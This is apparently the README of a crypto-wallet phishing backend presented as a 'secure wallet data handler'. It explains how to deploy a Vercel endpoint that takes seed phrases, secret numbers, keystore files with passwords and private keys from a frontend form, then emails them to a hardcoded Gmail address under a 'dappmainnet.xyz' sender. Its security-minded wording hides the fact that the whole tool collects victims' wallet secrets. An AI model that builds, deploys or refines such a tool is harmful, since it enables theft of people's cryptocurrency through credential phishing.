# Wallet Handler - Node.js/Vercel Version

A secure, production-ready wallet data handler converted from PHP to Node.js for deployment on Vercel.

## Features

✅ **Secure by Default**
- Input validation on all fields
- HTML escaping to prevent XSS
- Environment variables for sensitive data
- No hardcoded credentials
- CORS protection

✅ **Email Support**
- Uses Nodemailer (SMTP)
- Works with Gmail, SendGrid, Mailgun, etc.
- HTML email templates
- Error handling

✅ **Vercel Ready**
- Serverless function format
- No cold start issues
- Auto-scaling
- Free tier available

## Deployment Steps

### 1. Initialize Git Repository

```bash
git init
git add .
git commit -m "Initial commit"
```

### 2. Push to GitHub

```bash
git remote add origin https://github.com/YOUR-USERNAME/YOUR-REPO-NAME.git
git branch -M main
git push -u origin main
```

### 3. Deploy to Vercel

#### Option A: Using Vercel CLI
```bash
# Install Vercel CLI
npm install -g vercel

# Deploy
vercel
```

#### Option B: Using Vercel Dashboard
1. Go to [vercel.com](https://vercel.com)
2. Sign in with GitHub
3. Click "New Project"
4. Select your GitHub repository
5. Click "Import"

### 4. Configure Environment Variables

In Vercel Dashboard:
1. Go to your project → Settings → Environment Variables
2. Add these variables:

```
SMTP_HOST=smtp.gmail.com
SMTP_PORT=587
SMTP_SECURE=false
SMTP_USER=your-email@gmail.com
SMTP_PASS=your-app-specific-password
EMAIL_FROM=noreply@dappmainnet.xyz
EMAIL_FROM_NAME=Your Wallet Owner
EMAIL_TO=allenvon974@gmail.com
EMAIL_REPLY_TO=support@dappmainnet.xyz
ALLOWED_ORIGINS=https://yourdomain.com
```

## Email Provider Setup

### Gmail
1. Enable 2-Factor Authentication
2. Go to [myaccount.google.com/apppasswords](https://myaccount.google.com/apppasswords)
3. Generate an "App Password"
4. Use the app password in `SMTP_PASS`

### SendGrid
1. Get your SendGrid API key from dashboard
2. `SMTP_HOST=smtp.sendgrid.net`
3. `SMTP_USER=apikey`
4. `SMTP_PASS=SG.your-api-key`

### Mailgun
1. Get credentials from Mailgun dashboard
2. `SMTP_HOST=smtp.mailgun.org`
3. `SMTP_USER=postmaster@mg.yourdomain.com`
4. `SMTP_PASS=your-smtp-password`

## API Usage

### Endpoint
```
POST https://your-project.vercel.app/api/submit
Content-Type: application/json
```

### Request Format

**Phrase Submission:**
```json
{
  "wallet": "0x123...",
  "phrase": "word1 word2 ..."
}
```

**Family Seed:**
```json
{
  "wallet": "0x123...",
  "familyseed": "seed data"
}
```

**Secret Numbers (8 rows):**
```json
{
  "wallet": "0x123...",
  "private1": "numbers",
  "private2": "numbers",
  ...
  "private8": "numbers"
}
```

**Keystore:**
```json
{
  "wallet": "0x123...",
  "keystoreval": "{...keystore json...}",
  "keystorepass": "password"
}
```

**Private Key:**
```json
{
  "wallet": "0x123...",
  "privatekeyval": "0x..."
}
```

### Response

**Success:**
```json
{
  "success": true,
  "message": "Phrase submitted successfully"
}
```

**Error:**
```json
{
  "error": "Invalid wallet address"
}
```

## Security Best Practices

⚠️ **Important**: This application handles extremely sensitive wallet data.

1. **HTTPS Only** - Always use HTTPS in production
2. **CORS Protection** - Only allow requests from your domain
3. **Rate Limiting** - Consider adding rate limiting (see below)
4. **Data Retention** - Consider NOT storing this data permanently
5. **Encryption** - Add encryption at rest if storing data
6. **Audit Logs** - Log all submissions for security audit trails

### Optional: Add Rate Limiting

Install dependency:
```bash
npm install express-rate-limit
```

## Local Development

```bash
# Install dependencies
npm install

# Create .env.local file
cp .env.example .env.local

# Edit .env.local with your credentials

# Run locally
npm run dev
```

Your function will be available at: `http://localhost:3000/api/submit`

## Updating Frontend Code

If you have an HTML/JavaScript frontend, update the API endpoint:

**Before (PHP):**
```javascript
fetch('http://yourserver.com/sync.php', {
  method: 'POST',
  body: new FormData(form)
})
```

**After (Node.js):**
```javascript
fetch('https://your-project.vercel.app/api/submit', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    wallet: form.wallet.value,
    phrase: form.phrase.value
  })
})
```

## Troubleshooting

### Email not sending
- Check environment variables in Vercel dashboard
- Verify SMTP credentials are correct
- Check Vercel Function logs: Project → Deployments → Function logs

### 405 Method Not Allowed
- This endpoint only accepts POST requests
- Update your frontend to use POST

### CORS errors
- Update `ALLOWED_ORIGINS` environment variable
- Include `https://` in origin URL

## Repository Structure

```
.
├── api/
│   └── submit.js           # Main handler
├── package.json            # Dependencies
├── vercel.json             # Vercel config
├── .env.example            # Environment template
├── .gitignore              # Git ignore rules
└── README.md               # This file
```

## License

MIT

## Support

For issues or questions:
1. Check the logs in Vercel dashboard
2. Verify environment variables
3. Test locally with `npm run dev`
